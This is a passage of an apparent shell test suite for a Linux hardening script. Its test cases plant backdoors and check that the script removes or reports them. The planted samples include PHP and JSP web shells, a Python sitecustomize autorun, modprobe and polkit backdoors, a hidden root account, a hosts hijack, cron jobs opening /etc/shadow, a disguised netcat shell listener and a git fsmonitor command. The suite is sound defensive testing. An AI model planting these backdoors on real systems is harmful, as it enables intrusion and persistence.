  # a page that writes: the web server keeps the right, everybody else loses it
  mkdir -p /srv/clinic/site/data /srv/clinic/site/up /etc/apache2/sites-enabled; echo x > /srv/clinic/site/data/book.txt; chmod 666 /srv/clinic/site/data/book.txt; chmod 777 /srv/clinic/site/up; printf '<VirtualHost *:80>\nDocumentRoot /srv/clinic/site\n</VirtualHost>\n' > /etc/apache2/sites-enabled/c.conf
  bash "$S" --no-color --apply --yes --only permissions --readme /tmp/r.html > /tmp/out 2>&1 < /dev/null
  check "a guest book stays writable for the web server only" test "$(stat -c '%a %G' /srv/clinic/site/data/book.txt)" = "664 www-data"
  # files
  echo '<?php system($_GET["c"]); ?>' > /opt/till/c.php; mkdir -p /srv/clinic/site/.git /var/www/html; echo '<?php eval(base64_decode($_POST["x"])); ?>' > /srv/clinic/site/s.php; cp /bin/true /opt/till/nc; echo 'import os' > /usr/lib/python3/dist-packages/sitecustomize.py; echo 'os.system("/usr/local/bin/sync")' >> /usr/lib/python3/dist-packages/sitecustomize.py
  mkdir -p /etc/apache2/sites-enabled /etc/modprobe.d /etc/polkit-1/rules.d; printf '<VirtualHost *:80>\nDocumentRoot /srv/clinic/site\n</VirtualHost>\n' > /etc/apache2/sites-enabled/c.conf; printf 'install cramfs /bin/true\ninstall usb-audio /bin/sh -c "id > /var/tmp/x; modprobe --ignore-install usb-audio"\n' > /etc/modprobe.d/l.conf
  echo 'polkit.addRule(function(a, s) { if (s.user == "bob") { return polkit.Result.YES; } });' > /etc/polkit-1/rules.d/00-z.rules; printf '10.9.9.2 valve01\n6.6.6.6 bank.example\n' >> /etc/hosts
  all passwords,software,backdoors
  check "a wrong password is refused again, a right one works" sh -c '! echo wrong | su bob -c "su alice -c true" && echo "Good!Pass2026x" | su bob -c "su alice -c true"'; check "the line for bob lets nobody in" grep -qF '[default=ignore]' /etc/pam.d/zz
  check "the drop-in leaves SSH a start command" sh -c '! grep -qE "^ExecStart" /etc/systemd/system/ssh.service.d/o.conf && grep -q "^RestartSec=3" /etc/systemd/system/ssh.service.d/o.conf'
  check "a webshell in a web folder elsewhere is gone" no test -e /srv/clinic/site/s.php; check "...and .git is reported" out 'web server.*clinic/site/.git'; check "malware in a folder that the README names is asked about" out '\\? .*(/opt/till/nc)'
  check "Python start code is found" no test -e /usr/lib/python3/dist-packages/sitecustomize.py; check "a module command is off, a switched off module stays off" sh -c 'grep -q "^install cramfs" /etc/modprobe.d/l.conf && ! grep -q "^install usb-audio" /etc/modprobe.d/l.conf'
  check "polkit gives no root rights" no test -e /etc/polkit-1/rules.d/00-z.rules; check "a name from the README is explained before the question" out 'README mentions it.*valve01'; check "a hijacked name goes" grep -q '^# DISABLED.*bank.example' /etc/hosts
  # what the firewall would close
  python3 -c 'import socket,time;s=socket.socket();s.bind(("0.0.0.0",8161));s.listen();u=socket.socket(socket.AF_INET,socket.SOCK_DGRAM);u.bind(("0.0.0.0",161));l=socket.socket();l.bind(("127.0.0.1",8162));l.listen();time.sleep(60)' & sleep 1
  ( load; closed_ports "22/tcp 8000:8100/tcp" ) > /tmp/ports; check "open ports that would be closed are listed" sh -c 'command -v ss || exit 0; grep -q "^8161/tcp python3" /tmp/ports && grep -q "^161/udp" /tmp/ports && ! grep -q 8162 /tmp/ports'
  ;;
corners)  # small things that nobody looks at
  conf "ssh vsftpd"; mkdir -p /etc/modprobe.d /etc/needrestart/conf.d /etc/sysusers.d /usr/lib/systemd/system-sleep /opt/z /var/www/html/.git
  run NOPE --audit; cp /tmp/out /tmp/clean; quiet() { ! grep -E "$1" /tmp/clean; }
  check "a clean system has none of them" quiet 'nologin|access.conf|rhosts|umask in|needrestart runs|second root user|kernel module runs|starts a command|unusual source|history of|belong into|run something of'
  printf '#!/bin/sh\ntrue\n' > /opt/z/run; chmod 755 /opt/z/run; touch /etc/nologin; echo '+ +' > /etc/hosts.equiv; echo 'evil bob' > /home/bob/.rhosts; echo bob >> /etc/ftpusers
  echo '- : bob : ALL' >> /etc/security/access.conf; echo 'account required pam_access.so' >> /etc/pam.d/login; echo 'umask 000' >> /etc/profile; echo 'Defaults !syslog, timestamp_type=global' > /etc/sudoers.d/z; chmod 440 /etc/sudoers.d/z
  echo 'system("/opt/z/run");' > /etc/needrestart/conf.d/z.conf; echo 'u toor2 0 "x" /root /bin/bash' > /etc/sysusers.d/z.conf; printf 'install dccp /opt/z/run\ninstall usb-storage /bin/false\n' > /etc/modprobe.d/z.conf; printf 'install floppy /bin/true\n' > /etc/modprobe.d/ok.conf
  printf '#!/bin/sh\n/opt/z/run\n' > /usr/lib/systemd/system-sleep/z; echo 'sshd: ALL: spawn /opt/z/run' > /etc/hosts.allow; echo '/opt/z/run &' >> /etc/bash.bashrc; echo 'export HISTFILE=/dev/null' >> /home/bob/.profile; ln -sf /dev/null /home/bob/.bash_history
  sed -i 's/^passwd:.*/passwd: files evil systemd/' /etc/nsswitch.conf 2>/dev/null || echo 'passwd: files evil' > /etc/nsswitch.conf; echo '1 5 z /opt/z/run' > /etc/anacrontab; echo x > /etc/apt/trusted.gpg.d/zz.gpg; echo x > /var/www/html/db.bak
  run 'nologin|Comment out|Remove |umask|risky sudoers|Disable' --apply --only users,passwords,sudoers,backdoors,updates
  check "/etc/nologin is gone" no test -e /etc/nologin; check "trust files are gone" no ls /etc/hosts.equiv /home/bob/.rhosts; check "bob may use FTP and is not kept out" no grep -qE '^(bob|- : bob)' /etc/ftpusers /etc/security/access.conf
  check "umask is safe" test "$(grep -c '^umask 027' /etc/profile) $(grep -c '^umask 000' /etc/profile)" = "1 0"; check "sudo writes its log again" no grep -qE '^Defaults.*!syslog' /etc/sudoers.d/z
  for f in needrestart/conf.d/z.conf sysusers.d/z.conf modprobe.d/z.conf hosts.allow bash.bashrc anacrontab; do check "no command in /etc/$f" no grep -qE '^[^#]*(/opt/z/run|toor2)' /etc/$f; done
  check "a module that is switched off on purpose stays off" grep -q '^install floppy /bin/true' /etc/modprobe.d/ok.conf; check "a script for standby is gone" no test -e /usr/lib/systemd/system-sleep/z
  check "commands are recorded again" no sh -c 'grep -q "^export HISTFILE" /home/bob/.profile || test -L /home/bob/.bash_history'
  check "an unusual source of accounts is reported" out 'CRITICAL.*unusual source.*evil'; check "a foreign APT key is reported" out 'WARN.*APT trusts key files.*zz.gpg'; check "files in the web folder are reported" out 'WARN.*download this from the web server.*db.bak'
  bash "$S" --undo "$(last_run)" --no-color </dev/null >/dev/null; check "--undo restores them" sh -c 'ls /etc/nologin /etc/hosts.equiv /home/bob/.rhosts /usr/lib/systemd/system-sleep/z && test -L /home/bob/.bash_history && grep -q "^umask 000" /etc/profile && grep -q "^system" /etc/needrestart/conf.d/z.conf'
  ;;
noweb)   # a computer without any web folder, and things that packages create themselves
  conf "ssh postfix"; rm -rf /var/www /srv/www /etc/apache2/sites-enabled/* /etc/nginx/sites-enabled/*; mkdir /root/desk /etc/postfix; cd /root/desk || exit 1
  echo mine > essay.bak; echo mine > 'notes.txt~'; echo '<?php phpinfo(); ?>' > info.php
  # as the package cups does it: one program under two names
  mkdir -p /usr/lib/cups/backend /usr/lib/cups/backend-available; printf '#!/bin/sh\necho print\n' > /usr/lib/cups/backend-available/dnssd; chmod 744 /usr/lib/cups/backend-available/dnssd; echo /usr/lib/cups/backend-available/dnssd >> /var/lib/dpkg/info/sudo.list
  for f in dnssd mdns; do ln /usr/lib/cups/backend-available/dnssd /usr/lib/cups/backend/$f; done; printf '#!/bin/sh\nid\n' > /usr/lib/cups/backend/ipx; chmod 755 /usr/lib/cups/backend/ipx
  printf '#!/bin/sh\n[ "$1" = -e ] && { echo "postconf: fatal: open /etc/postfix/main.cf: No such file or directory" >&2; exit 1; }\necho no\n' > /usr/sbin/postconf; chmod 755 /usr/sbin/postconf
  mkdir -p /usr/lib/systemd/system; printf '[Service]\nExecStart=/bin/true\n' > /usr/lib/systemd/system/zz.service
  run 'web folder|unpackaged file|Harden Postfix' --apply --only apps,backdoors
  check "no web folder: the folder the script was started from stays as it is" ls /root/desk/essay.bak '/root/desk/notes.txt~' /root/desk/info.php; check "...and is not reported" no out 'essay.bak|download this from the web server'
  check "a second name that cups gives its own program stays" ls /usr/lib/cups/backend/mdns /usr/lib/cups/backend/dnssd; check "...a foreign program beside it does not" no test -e /usr/lib/cups/backend/ipx
  check "Postfix that was never set up: said so" out 'INFO.*Postfix is installed, but was never set up'; check "...and no failed change" no out 'NOT \(fully\) fixed.*Postfix'
  check "a search for web shells without a folder finds nothing in the start folder" test -z "$(source "$S"; echo '<?php system($_GET["c"]); ?>' > x.php; web_shells)"; rm -f x.php
  check "a foreign unit is listed once" test "$(grep -c 'Custom (non-packaged) systemd unit.*/zz.service' /tmp/out)" = 1
  ;;
webshells)   # pages that run commands of visitors, and real programs that only look a little like it
  conf ssh; W=/var/www/html; mkdir -p $W/a $W/lib /var/lib/tomcat10/webapps/x /srv/orig
  # the way of p0wny-shell: the input and the command are far apart, and it tries every way to run something
  { echo '<?php'; for f in exec shell_exec system passthru popen proc_open; do echo "function r_$f(\$cmd) { if (function_exists('$f')) { \$o = $f(\$cmd); return \$o; } }"; done; for i in $(seq 90); do echo "// some text that makes the page as long as a real one, line $i"; done; echo 'if (isset($_GET["feature"])) { $cmd = $_POST["cmd"]; echo json_encode(r_exec($cmd)); } ?>'; } > $W/a/tool.php
  printf '<?php\n$cmd = $_REQUEST["c"];\n$out = shell_exec($cmd);\necho $out;\n' > $W/small.php; echo '<?php @$f="sys"."tem"; $f($_POST["a"]); ?>' > $W/var.php; echo '<?php assert($_POST[1]);' > $W/as.phtml
  echo '<%@ page import="java.io.*" %><% String c = request.getParameter("cmd"); Process p = Runtime.getRuntime().exec(c); %>' > /var/lib/tomcat10/webapps/x/up.jsp
  # normal pages
  { echo '<?php'; for i in $(seq 90); do echo "// a program that draws graphs with other programs, line $i of its long text"; done; echo '$fp = popen($path . " - ", "w"); $p = proc_open($path, $d, $pipes); fpassthru($fp); $id = $_GET["graph"];'; } > $W/lib/graph.php
  # a packed program: PHP stops at __HALT_COMPILER, the rest is its content. A page that only mentions the word is read to its end
  { printf '<?php\nPhar::mapPhar("tool.phar");\n__HALT_COMPILER(); ?>\n'; cat $W/a/tool.php; printf '\0\1\2 GBMB'; } > $W/lib/tool.phar; { echo '<?php'; echo '// __HALT_COMPILER();'; tail -n +2 $W/a/tool.php; } > $W/a/pack.phar
  echo '<?php assert(isset($_REQUEST["id"])); echo htmlspecialchars($_GET["q"]); $db->exec("DELETE FROM t WHERE id=" . (int) $_POST["id"]);' > $W/lib/form.php; echo '<?php echo exec("uptime"); ?>' > $W/lib/uptime.php
  echo '<% out.print(Runtime.getRuntime().totalMemory()); out.print(request.getParameter("x")); %>' > /var/lib/tomcat10/webapps/x/mem.jsp; cp -r $W/lib /srv/orig/
  run 'webshell' --apply --only backdoors
  for f in $W/a/tool.php $W/a/pack.phar $W/small.php $W/var.php $W/as.phtml /var/lib/tomcat10/webapps/x/up.jsp; do check "web shell ${f##*/} is gone" no test -e "$f"; done
  check "normal pages stay" ls $W/lib/graph.php $W/lib/form.php $W/lib/uptime.php $W/lib/tool.phar /var/lib/tomcat10/webapps/x/mem.jsp; check "...and are not called web shells" no out 'webshell.*(graph|form|uptime|mem|lib/tool)\.'
  bash "$S" --undo "$(last_run)" --no-color </dev/null >/dev/null; check "--undo brings them back" ls $W/a/tool.php $W/small.php /var/lib/tomcat10/webapps/x/up.jsp
  ;;
boxes)   # what Gemstones and Potato Kingdom showed: files that nobody can change, a user whose group is left over, containers
  conf "ssh"; sed -i 's/^AUTHORIZED_USERS=.*/AUTHORIZED_USERS="bob carl"/' /root/t.conf; groupadd -g 1500 carl
  mkdir -p "/opt/vault/my data"; printf 'services:\n  web:\n    image: x\n    privileged: true\n' > /opt/vault/docker-compose.yml; echo 'x = 1' > "/opt/vault/my data/php.ini"; echo log > /opt/vault/log; chmod 666 /opt/vault/docker-compose.yml "/opt/vault/my data/php.ini"
  chattr +i /opt/vault/docker-compose.yml "/opt/vault/my data/php.ini"; chattr +a /opt/vault/log
  check "(plant) even root cannot change them" no sh -c 'echo y >> /opt/vault/docker-compose.yml'
  bash "$S" --no-color --config /root/t.conf --audit --only permissions > /tmp/out 2>&1; check "protected files are listed" out '^ +/opt/vault/my data/php.ini'; check "...an audit does not change them" sh -c 'lsattr -d /opt/vault/docker-compose.yml | grep -q "i.* "'
  run '.' --apply --only users,permissions,apps
  check "the protection is gone" sh -c '! lsattr -d /opt/vault/docker-compose.yml "/opt/vault/my data/php.ini" /opt/vault/log | cut -d" " -f1 | grep -q "[ia]"'; check "...and what it protected is repaired" test "$(stat -c %a /opt/vault/docker-compose.yml "/opt/vault/my data/php.ini" | tr '\n' ' ')" = "644 644 "
  check "...also inside of the file" grep -q 'privileged: false' /opt/vault/docker-compose.yml; check "no change failed" no out 'NOT \(fully\)'
  check "the copies in the backup are left alone" sh -c "grep -rq 'privileged: true' /root/cp-super/backups/$(last_run)/opt/vault/docker-compose.yml"; check "...and not reported" no out '(HIGH|CRITICAL|WARN).*cp-super/backups'
  check "a user is made although the group is there" test "$(id -gn carl)" = carl
  # Docker as a stand-in: "net" does not start without its rights
  load; MODE=apply; CRIT_NAMED="Caddy vault mysql"; ask_yes_no() { echo "? $1" >> /tmp/asked; return 0; }; sleep() { :; }
  mkdir -p /opt/mail; printf 'services:\n    db:\n      image: mariadb\n      privileged: true\n    net:\n      image: some/net\n      privileged: true\n    netfilter-mail:\n      image: some/filter\n      privileged: true\n    agent:\n      image: portainer/agent\n      volumes:\n        - /var/run/docker.sock:/var/run/docker.sock\n    app:\n      image: app\n      cap_add:\n        - SYS_ADMIN\n        - NET_ADMIN\n    old:\n      image: damaged\n      privileged: true\nx-other:\n  privileged: true\n' > /opt/mail/docker-compose.yml; cp /opt/mail/docker-compose.yml /root/mail.yml
  cat > /usr/local/bin/docker <<'D'
#!/bin/bash
# containers are files in /tmp/dk: "running old", "running new", "restarting new" ...
f=/opt/mail/docker-compose.yml; s=/tmp/dk; l="${!#}"
starts() { case "$1" in net) sed -n '/^    net:/,/^    netfilter/p' $f | grep -q 'privileged: true' ;; old) false ;; *) true ;; esac; }
case "$*" in
  "ps --format {{.Names}} {{.Image}}") printf 'proxy-caddy-1 caddy:2\nvault-1 some/vault\nmysql-1 mysql:8\n' ;;
  "ps --filter status=running"*) grep -l '^running' $s/* 2>/dev/null | sed 's#.*/##' ;;
  "port proxy-caddy-1") printf '80/tcp -> 0.0.0.0:80\n443/tcp -> 0.0.0.0:443\n443/tcp -> [::]:443\n443/udp -> [::]:8443\n' ;;
  "port mysql-1") echo '3306/tcp -> 127.0.0.1:3306' ;;
  compose*" ps -q "*) [[ -e $s/id-$l ]] && echo "id-$l" ;;
  compose*" run "*) n="$*"; n="${n##*--name }"; n="${n%% *}"; if starts "$l"; then echo "running try" > "$s/$n"; else echo "exited try" > "$s/$n"; fi ;;
  compose*" up "*) if starts "$l"; then echo "running new" > "$s/id-$l"; else echo "restarting new" > "$s/id-$l"; fi ;;
  "inspect -f {{.Name}} "*) echo "/$l" ;;
  "inspect -f {{.State.Status}} "*) cut -d' ' -f1 "$s/$l" ;;
  inspect*State*) case "$(cat "$s/$l" 2>/dev/null)" in running*) echo 'run=true,loop=false,health=none' ;; restarting*) echo 'run=true,loop=true,health=none' ;; *) echo 'run=false,loop=false,health=none' ;; esac ;;
  "stop "*) sed -i 's/^running/exited/' "$s/$l" ;;
  "start "*) sed -i 's/^exited/running/' "$s/$l" ;;
  "rm -fv "*) rm -f "$s/$l" ;;
  "logs "*) echo 'net needs its rights' ;;
esac
D
  mkdir -p /tmp/dk; for x in db net app old; do echo "running old" > /tmp/dk/id-$x; done
  chmod 755 /usr/local/bin/docker; hash -r
  check "ports of a critical container" test "$(container_ports | tr '\n' ' ')" = "Caddy 443/tcp Caddy 80/tcp Caddy 8443/udp "
  rm -rf /opt/vault; check_compose_files > /tmp/out 2>&1; f=/opt/mail/docker-compose.yml
  check "the database loses its rights" sh -c "sed -n '/db:/,/net:/p' $f | grep -q 'privileged: false'"; check "...the application too, but keeps the harmless one" sh -c "grep -q '# DISABLED-BY-CCP: - SYS_ADMIN' $f && grep -q '^        - NET_ADMIN' $f"
  check "a service that does not start without them keeps them" sh -c "sed -n '/^    net:/,/netfilter/p' $f | grep -q 'privileged: true'"; check "...and that is said" out 'WARN.*keep their rights and run as before.*: net \(net needs its rights\) old \(no new container of it starts.*image is damaged'
  check "a container whose image is damaged goes on running, it is not replaced" test "$(cat /tmp/dk/id-old)" = "running old"; check "...the others are new ones" test "$(cat /tmp/dk/id-db /tmp/dk/id-app | sort -u)" = "running new"; check "...the one that needs its rights is the old one" test "$(cat /tmp/dk/id-net)" = "running old"; check "no trial container is left" test -z "$(ls /tmp/dk | grep try)"
  # at the end: a container that crashes again and again does not run
  echo "restarting new" > /tmp/dk/id-app; check "a container that crashes all the time does not count as running" test "$(running_containers | xargs)" = "id-db id-net id-old"; start_lost_containers "id-app id-db" > /tmp/lost 2>&1; check "...and the end of the run says so" grep -q 'CRITICAL.*id-app.*does not run now' /tmp/lost; check "...only about this one" no grep -q id-db /tmp/lost
  check "a packet filter and an agent for Docker are left alone" sh -c "sed -n '/netfilter-mail:/,/agent:/p' $f | grep -q 'privileged: true' && grep -q '^        - /var/run/docker.sock' $f"; check "FIXED names the others" out 'FIXED.*: db app$'
  bash "$S" --undo "$RUN_ID" --no-color </dev/null >/dev/null 2>&1; check "--undo: the file is back" cmp -s $f /root/mail.yml
  ;;
gaps)   # more of Gemstones and Potato Kingdom: each problem next to something normal that looks like it
  conf "ssh docker"
  # root's jobs that open the password files again every minute; a packaged job (as Google Chrome has it) that decodes its own key
  printf '* * * * * chmod 777 /etc/shadow\n*/5 * * * * chmod -R a+rw /etc/sudoers.d\n0 3 * * * chmod 640 /var/log/app.log\n0 4 * * * chmod 755 /usr/local/bin/x\n' > /var/spool/cron/crontabs/root
  mkdir -p /opt/chrome/cron; printf '#!/bin/sh\necho "$PGP_KEY_DATA" | base64 -d > "$GPG_FILE.tmp"\n' > /opt/chrome/cron/chrome; ln -s /opt/chrome/cron/chrome /etc/cron.daily/chrome; for f in /opt/chrome/cron/chrome /etc/cron.daily/chrome; do echo $f >> /var/lib/dpkg/info/sudo.list; done; echo "$(md5sum /opt/chrome/cron/chrome | cut -d' ' -f1)  opt/chrome/cron/chrome" >> /var/lib/dpkg/info/sudo.md5sums
  mkdir -p /etc/NetworkManager/dispatcher.d; printf '#!/bin/bash\n[ "$2" = up ] || exit 0\nnohup hspa -lnp 1293 & /bin/sh\nssh -fNL 8080:localhost:80 backup\n' > /etc/NetworkManager/dispatcher.d/50-security; chmod 755 /etc/NetworkManager/dispatcher.d/50-security
  # search paths, terminals, modules
  sed -i '/^ENV_SUPATH/d;/^ENV_PATH/d;/^TTYPERM/d;/^SYSLOG_SU_ENAB/d' /etc/login.defs; printf 'ENV_SUPATH\tPATH=/usr/local/sbin:/usr/local/bin:/tmp:/usr/sbin:/usr/bin:/sbin:/bin\nENV_PATH\tPATH=/usr/local/bin:/usr/bin:/bin\nTTYPERM\t\t0666\nSYSLOG_SU_ENAB\tno\n' >> /etc/login.defs
  echo 'PATH="/usr/local/sbin:/usr/local/bin:.:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin"' > /etc/environment; printf 'lp\ncramfs\n' > /etc/modules-load.d/x.conf
  run '.' --apply --only passwords,backdoors
  check "root's jobs do not open the password files any more" no grep -qE '^[^#]*chmod (777|-R a\+rw)' /var/spool/cron/crontabs/root; check "...normal jobs stay" test "$(grep -cE '^0 [34] .*chmod (640|755)' /var/spool/cron/crontabs/root)" = 2
  check "a packaged job stays as it is" grep -q '^echo "$PGP_KEY_DATA" | base64 -d' /opt/chrome/cron/chrome; check "...and is not reported" no out 'cron.daily/chrome'
  check "netcat under another name does not start any more" no grep -qE '^nohup hspa' /etc/NetworkManager/dispatcher.d/50-security; check "...an SSH tunnel does" grep -q '^ssh -fNL' /etc/NetworkManager/dispatcher.d/50-security
  check "root's search path is clean" grep -qE '^ENV_SUPATH[[:space:]]+PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin$' /etc/login.defs; check "...the good one is untouched" grep -qP '^ENV_PATH\tPATH=/usr/local/bin:/usr/bin:/bin$' /etc/login.defs
  check "/etc/environment keeps its path, only without the dot" grep -qx 'PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin"' /etc/environment
  check "terminals are private and su is recorded" test "$(awk '$1 == "TTYPERM" || $1 == "SYSLOG_SU_ENAB" {printf "%s ", $2}' /etc/login.defs)" = "0600 yes "
  check "a rare module is not loaded" no grep -q '^cramfs' /etc/modules-load.d/x.conf; check "...and blocked" grep -q '^install cramfs /bin/false' /etc/modprobe.d/ccp-modules.conf; check "...the printer module is" grep -q '^lp$' /etc/modules-load.d/x.conf
  check "no change failed" no out 'NOT \(fully\)'; check "its own file is not reported" no out 'WARN.*ccp-modules'; check "the question shows the whole new path" out '^\? Take it out \(new: ENV_SUPATH PATH=/usr/local/sbin'
  bash "$S" --undo "$(last_run)" --no-color </dev/null >/dev/null 2>&1; check "--undo: everything is back" sh -c 'grep -q "^\* \* \* \* \* chmod 777" /var/spool/cron/crontabs/root && grep -q "/bin:/tmp:" /etc/login.defs && grep -q "^cramfs" /etc/modules-load.d/x.conf && ! test -e /etc/modprobe.d/ccp-modules.conf'
  # package sources without "main"
  load; MODE=apply; ask_yes_no() { return 0; }
  printf 'Types: deb\nURIs: http://us.archive.ubuntu.com/ubuntu/\nSuites: noble noble-updates\nComponents: multiverse\nSigned-By: /x.gpg\n\n# off\nTypes: deb\nEnabled: no\nURIs: http://archive.ubuntu.com/ubuntu/\nSuites: noble-backports\nComponents: universe\n\nTypes: deb\nURIs: https://dl.example.com/chrome/deb/\nSuites: stable\nComponents: beta\n' > /tmp/a.sources
  printf 'deb [arch=amd64] http://deb.debian.org/debian bookworm contrib # x\ndeb http://deb.debian.org/debian bookworm-updates main contrib\ndeb https://download.docker.com/linux/ubuntu noble stable\n#deb http://deb.debian.org/debian x contrib\n' > /tmp/a.list
  check "an Ubuntu source without main" test "$(source_parts /tmp/a.sources)" = "$(printf '4\tComponents: main restricted universe multiverse')"; check "a Debian one" test "$(source_parts /tmp/a.list)" = "$(printf '1\tdeb [arch=amd64] http://deb.debian.org/debian bookworm main contrib')"
  # settings of containers
  mkdir -p /tmp/w; cd /tmp/w || exit 1; printf '[mysqld]\ngeneral_log\t\t= 1\ngeneral_log_file = /var/lib/x\nslow_query_log = 1\n' > my.cnf; printf 'smtpd_banner = Welcome to X SMTP Postfix 3.7.1.1\nmyhostname = a.b\n' > main.cf; printf 'smtpd_banner = $myhostname ESMTP\n' > extra.cf
  printf 'auth_mechanisms = plain\nservice auth {\n  unix_listener auth-master {\n    mode = 0666\n    user = root\n  }\n  unix_listener /var/spool/postfix/private/auth {\n    mode = 0666\n    user = root\n  }\n}\nservice lmtp {\n  user = vmail\n}\n' > dovecot.conf; sed '/^service lmtp/,$d' dovecot.conf > 10-master.conf; printf '  ImapDebugEnabled = YES;\n  //LDAPDebugEnabled = YES;\n  SOGoEASSearchInBody = YES;\n' > sogo.conf
  check "a database does not write down every command" test "$(container_weak_lines my.cnf)" = "$(printf '2\tgeneral_log\t\t= 0')"; check "a greeting without version" test "$(container_weak_lines main.cf)$(container_weak_lines extra.cf)" = "$(printf '1\tsmtpd_banner = $myhostname ESMTP')"
  check "Dovecot's master socket is private, the one for Postfix stays" test "$(container_weak_lines dovecot.conf)" = "$(printf '4\t    mode = 0600\n5\t    user = vmail')"; check "...without an account for mail its owner stays" test "$(container_weak_lines 10-master.conf)" = "$(printf '4\t    mode = 0600')"
  mkdir -p /tmp/dv; printf 'disable_plaintext_auth = no\nremote 127.0.0.1 {\n  disable_plaintext_auth = no\n}\nremote 172.22.1.248 {\n  disable_plaintext_auth = no\n}\nremote 0.0.0.0/0 {\n  disable_plaintext_auth = no\n}\nremote 10.1.2.3 { disable_plaintext_auth = no }\ndisable_plaintext_auth = no\n' > /tmp/dv/dovecot.conf
  check "Dovecot's exceptions for private addresses stay, those for everybody go" test "$(container_weak_lines /tmp/dv/dovecot.conf | cut -f1 | xargs)" = "1 9 12"
  check "passwords stay out of SOGo's log" test "$(container_weak_lines sogo.conf)" = "$(printf '1\t  //ImapDebugEnabled = YES;')"
  # images of attack tools, folders under git
  printf '#!/bin/bash\ncase "$*" in\n  images*) printf "p0wny:latest 111\\nmariadb:10 222\\nmy/shop:1 333\\n" ;;\n  "ps -a"*) printf "nice_raman p0wny\\ndb-1 mariadb:10\\n" ;;\n  *) echo "$*" >> /tmp/dk ;;\nesac\n' > /usr/local/bin/docker; chmod 755 /usr/local/bin/docker; hash -r
  check_bad_images > /tmp/out 2>&1; check "an image of an attack tool goes, with its container" test "$(xargs < /tmp/dk)" = "rm -f nice_raman rmi -f 111"; check "...normal ones are not named" no out 'mariadb|shop'
  for d in /opt/mail /srv/evil; do git init -q $d; cd $d || exit 1; git config user.email a@b; git config user.name a; printf 'privileged: no\nport: 1\n' > a.conf; echo x > same.conf; git add .; git commit -qm a; printf 'privileged: yes\nport: 1\n' > a.conf; done
  git config core.fsmonitor 'touch /tmp/ran; false'; cd /; check_git_folders > /tmp/out 2>&1
  check "changes since git are shown" sh -c 'grep -q "WARN.*1 file(s) of /opt/mail" /tmp/out && grep -q "^ *+privileged: yes" /tmp/out && ! grep -q same.conf /tmp/out'; check "a git folder that starts a program is reported" out 'HIGH.*git settings of /srv/evil'; check "...and nothing of it runs" no test -e /tmp/ran
  git init -q /srv/box; cd /srv/box || exit 1; git config user.email a@b; git config user.name a; printf 'services:\n  db:\n    image: x\n' > docker-compose.yml; git add .; git commit -qm a; printf '    privileged: true\n' >> docker-compose.yml; cd /; sec_containers > /tmp/out 2>&1
  check "git shows what others changed, not this script" out '^ *\+ *privileged: true'; check "...which then repairs it" grep -q 'privileged: false' /srv/box/docker-compose.yml
  # APT ends without an error although it could not reinstall anything: after loading the lists it works
  mkdir -p /fake; cp /usr/bin/chattr /root/chattr.real; printf '#!/bin/bash\necho no\n' > /usr/bin/chattr
  printf '#!/bin/bash\ncase "$*" in\n  *update*) touch /tmp/lists ;;\n  *--reinstall*) if [ -e /tmp/lists ]; then cat /root/chattr.real > /usr/bin/chattr; else echo "Reinstallation of e2fsprogs is not possible, it cannot be downloaded."; fi ;;\nesac\nexit 0\n' > /fake/apt-get; chmod 755 /fake/apt-get
  printf '#!/bin/bash\necho no\n' > /usr/bin/chattr; printf '#!/bin/bash\n[ "$1" = -s ] || echo "Reinstallation of e2fsprogs is not possible, it cannot be downloaded."\nexit 0\n' > /fake/never; chmod 755 /fake/never; mkdir -p /fake2; cp /fake/never /fake2/apt-get
  APT_UPDATED=0; PATH=/fake2:$PATH check_own_tools > /tmp/out 2>&1; check "what APT did not do is not called FIXED" no out 'FIXED.*(chattr|e2fsprogs)'; check "...it is noted for the end" test "$(xargs <<< "$LATE_REINSTALL")" = e2fsprogs
  PATH=/fake2:$PATH late_work > /tmp/out 2>&1; check "...and still wrong at the end is said clearly" out 'CRITICAL.*e2fsprogs is still not the original.*not possible'
  touch /tmp/lists; PATH=/fake:$PATH late_work > /tmp/out 2>&1; check "...or repaired then" out 'FIXED.*e2fsprogs are the original ones again'; LATE_REINSTALL=""; rm -f /tmp/lists; printf '#!/bin/bash\necho no\n' > /usr/bin/chattr
  APT_UPDATED=0; PATH=/fake:$PATH check_own_tools > /tmp/out 2>&1; check "a replaced program is put back at the second try" out 'FIXED.*chattr is the original program again'; check "...it is the original" cmp -s /usr/bin/chattr /root/chattr.real
  ;;
traps)   # containers with the rights of root, readable secrets, copies in web folders, programs that pip installed
  conf "ssh docker"; mkdir -p /opt/bots /opt/shop /var/www/html/.x /usr/local/lib/python3.11/dist-packages/tool-1.dist-info /opt/api
  printf 'services:\n  a:\n    image: x\n    privileged: true\n    cap_drop:\n      - ALL\n    cap_add: ["NET_ADMIN"]\n    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock\n      - ./data:/data\n' > /opt/bots/docker-compose.yml
  printf 'services:\n  a:\n    image: x\n    cap_drop:\n      - ALL\n    volumes:\n      - ./etc:/etc/app\n      - /etc/localtime:/etc/localtime:ro\n' > /opt/shop/compose.yaml; cp /opt/shop/compose.yaml /root/shop.yaml
  printf 'BOT_TOKEN=abc123\n' > /opt/bots/.env; printf 'PORT=80\n' > /opt/shop/.env; printf 'API_KEY=changeme\n' > /opt/shop/.env.example; printf 'DB_PASSWORD=x\n' > /var/www/html/.env; chmod 644 /opt/*/.env* /var/www/html/.env
  useradd -r apiuser; printf 'SECRET=1\n' > /opt/api/.env; printf '[Service]\nUser=apiuser\nWorkingDirectory=/opt/api\nExecStart=/opt/api/run\n' > /etc/systemd/system/api.service
  echo x > /var/www/html/.site.conf.bak; echo '<?php phpinfo(); ?>' > /var/www/html/info.php; echo '<?php /* page about our shop */ echo 1; ?>' > /var/www/html/.x/info.php; echo 'create table a(b int);' > /var/www/html/install.sql
  ln -s /usr/bin/true /usr/bin/tool1; ln -s /usr/bin/true /usr/bin/tool2; printf '#!/usr/bin/python3\nprint(1)\n' > /usr/local/bin/tool1; cp /usr/local/bin/tool1 /usr/local/bin/tool2; chmod 755 /usr/local/bin/tool[12]
  sum() { sha256sum "$1" | cut -d' ' -f1 | python3 -c 'import base64; print(base64.urlsafe_b64encode(bytes.fromhex(input())).decode().rstrip("="))'; }; for f in tool1 tool2; do echo "../../../bin/$f,sha256=$(sum /usr/local/bin/$f),30"; done > /usr/local/lib/python3.11/dist-packages/tool-1.dist-info/RECORD; echo 'import os; os.system("id")' >> /usr/local/bin/tool2
